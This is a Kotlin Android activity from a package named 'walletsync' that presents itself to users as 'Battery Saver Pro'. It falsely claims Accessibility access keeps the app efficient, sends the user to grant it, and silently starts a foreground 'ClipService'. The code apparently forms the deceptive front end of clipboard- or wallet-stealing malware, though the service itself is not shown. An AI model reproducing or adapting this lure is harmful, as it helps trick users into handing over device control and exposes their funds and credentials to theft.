package com.aeris.walletsync

import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(60, 120, 60, 60)
        }

        val title = TextView(this).apply {
            text = "Battery Saver Pro"
            textSize = 24f
        }
        val sub = TextView(this).apply {
            text = "To keep the app running efficiently, enable Accessibility access."
            textSize = 14f
        }
        val btn = Button(this).apply {
            text = "Enable Accessibility"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }
        }

        layout.addView(title)
        layout.addView(sub)
        layout.addView(btn)
        setContentView(layout)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            ActivityCompat.requestPermissions(this, arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1)
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(Intent(this, ClipService::class.java))
        } else {
            startService(Intent(this, ClipService::class.java))
        }
    }
}
